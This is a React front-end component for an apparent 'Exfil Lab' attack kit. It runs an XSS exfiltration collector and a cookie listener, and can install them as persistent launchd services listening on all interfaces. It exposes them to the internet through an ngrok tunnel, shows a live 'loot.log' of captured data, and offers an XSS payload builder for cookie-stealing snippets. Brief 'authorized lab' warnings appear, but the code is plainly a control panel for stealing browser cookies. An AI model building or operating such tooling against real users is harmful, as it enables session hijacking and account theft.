import React, { useEffect, useState, useCallback } from 'react'
import { api } from '../api'
import { Card, Field } from '../ui'

function ServiceCard({ svc, title, desc, setFocusJob }) {
  const [state, setState] = useState(null)
  const [supervised, setSupervised] = useState('app')
  const [err, setErr] = useState(null)

  const refresh = useCallback(async () => {
    try { setState(await api(`/exfil/${svc}/state`)) } catch (e) { setErr(e.message) }
  }, [svc])

  useEffect(() => { refresh(); const id = setInterval(refresh, 3000); return () => clearInterval(id) }, [refresh])

  const start = async () => {
    setErr(null)
    try {
      // launchd install asserts authorization; app mode is local-only
      const res = await api(`/exfil/${svc}/start`, { supervised, authorized: supervised === 'launchd' })
      if (res.job_id) setFocusJob(res.job_id)
      refresh()
    } catch (e) { setErr(e.message) }
  }
  const stop = async () => { setErr(null); try { await api(`/exfil/${svc}/stop`, { supervised }); refresh() } catch (e) { setErr(e.message) } }

  const appRunning = state?.app
  const ld = state?.launchd || {}

  return (
    <Card title={title} sub={desc}>
      <div className="row" style={{ marginBottom: 8 }}>
        <span className={`pill ${appRunning ? 'running' : 'stopped'}`}>app: {appRunning ? `pid ${appRunning.pid}` : 'stopped'}</span>
        <span className={`pill ${ld.running ? 'running' : 'stopped'}`}>
          launchd: {ld.supported === false ? 'n/a' : ld.installed ? (ld.running ? `running pid ${ld.pid || '?'}` : 'installed') : 'not installed'}
        </span>
        <span className="pill">port {state?.port}</span>
      </div>
      <Field label="Supervision">
        <select className="in" value={supervised} onChange={(e) => setSupervised(e.target.value)}>
          <option value="app">app (stops with the Mac)</option>
          <option value="launchd">launchd (always-on: restarts on crash, login, reboot)</option>
        </select>
      </Field>
      {supervised === 'launchd' && (
        <div className="warnbox">Installing an always-on service binds 0.0.0.0 permanently and
          survives reboot. Clicking <b>Install &amp; start</b> confirms this is authorized use.</div>
      )}
      <div className="row">
        <button className="btn primary" onClick={start}>
          {supervised === 'launchd' ? 'Install & start' : 'Start'}
        </button>
        <button className="btn danger" onClick={stop}>{supervised === 'launchd' ? 'Uninstall' : 'Stop'}</button>
      </div>
      {err && <div className="out" style={{ color: 'var(--err)' }}>{err}</div>}
    </Card>
  )
}

function Ngrok() {
  const [res, setRes] = useState(null)
  const [port, setPort] = useState(8000)
  const [busy, setBusy] = useState(false)
  const start = async () => { setBusy(true); try { setRes(await api('/exfil/ngrok/start', { port: Number(port) })) } finally { setBusy(false) } }
  const stop = async () => { await api('/exfil/ngrok/stop', {}); setRes(null) }
  return (
    <Card title="ngrok tunnel" sub="ngrok.sh — expose a local collector/listener to the internet">
      <div className="warnbox">A tunnel makes a port on this machine reachable from anywhere. Use only for authorized lab exercises.</div>
      <Field label="Local port"><input className="in" type="number" value={port} onChange={(e) => setPort(e.target.value)} /></Field>
      <div className="row">
        <button className="btn primary" onClick={start} disabled={busy}>Start tunnel</button>
        <button className="btn danger" onClick={stop}>Stop</button>
      </div>
      {res && <pre className="out">public_url: {res.public_url || '(starting — refresh)'}{'\n'}job #{res.job_id} → port {res.port}</pre>}
    </Card>
  )
}

function Loot() {
  const [data, setData] = useState({ lines: [] })
  const refresh = useCallback(async () => { try { setData(await api('/exfil/loot?tail=60')) } catch { /* */ } }, [])
  useEffect(() => { refresh(); const id = setInterval(refresh, 2000); return () => clearInterval(id) }, [refresh])
  return (
    <Card title="loot.log" sub={`pageDOM.sh — live capture log (${data.total ?? 0} lines total)`}>
      <pre className="out" style={{ maxHeight: 300 }}>{data.lines.length ? data.lines.join('\n') : '(empty)'}</pre>
    </Card>
  )
}

function Payload() {
  const [v, setV] = useState({ collector_url: '', kind: 'img' })
  const [out, setOut] = useState(null)
  const build = async () => { setOut(await api('/exfil/payload', { collector_url: v.collector_url || undefined, kind: v.kind })) }
  return (
    <Card title="XSS payload builder" sub="collector.py / listener.py cookie-exfil snippet">
      <div className="grid2">
        <Field label="Collector URL (blank = localhost:8000)"><input className="in" value={v.collector_url} onChange={(e) => setV({ ...v, collector_url: e.target.value })} placeholder="https://xxxx.ngrok.app" /></Field>
        <Field label="Technique"><select className="in" value={v.kind} onChange={(e) => setV({ ...v, kind: e.target.value })}>
          <option value="img">img onerror</option><option value="fetch">fetch()</option><option value="image">new Image()</option>
        </select></Field>
      </div>
      <div className="row"><button className="btn primary" onClick={build}>Build payload</button></div>
      {out && <pre className="out">{out.payload}</pre>}
    </Card>
  )
}

export default function ExfilPanel({ setFocusJob }) {
  return (
    <div>
      <h2 className="pt">Exfil Lab</h2>
      <p className="ptsub">Run the XSS exfil collector and cookie listener (app-managed or launchd
        always-on), expose them with ngrok, watch loot.log live, and build payloads.</p>
      <div className="grid2">
        <ServiceCard svc="collector" title="XSS exfil collector" desc="collector.py :8000 — logs hits to loot.log, returns a 1×1 gif" setFocusJob={setFocusJob} />
        <ServiceCard svc="listener" title="Cookie listener" desc="listener.py :8080 — prints captured cookies" setFocusJob={setFocusJob} />
      </div>
      <Ngrok />
      <Loot />
      <Payload />
    </div>
  )
}
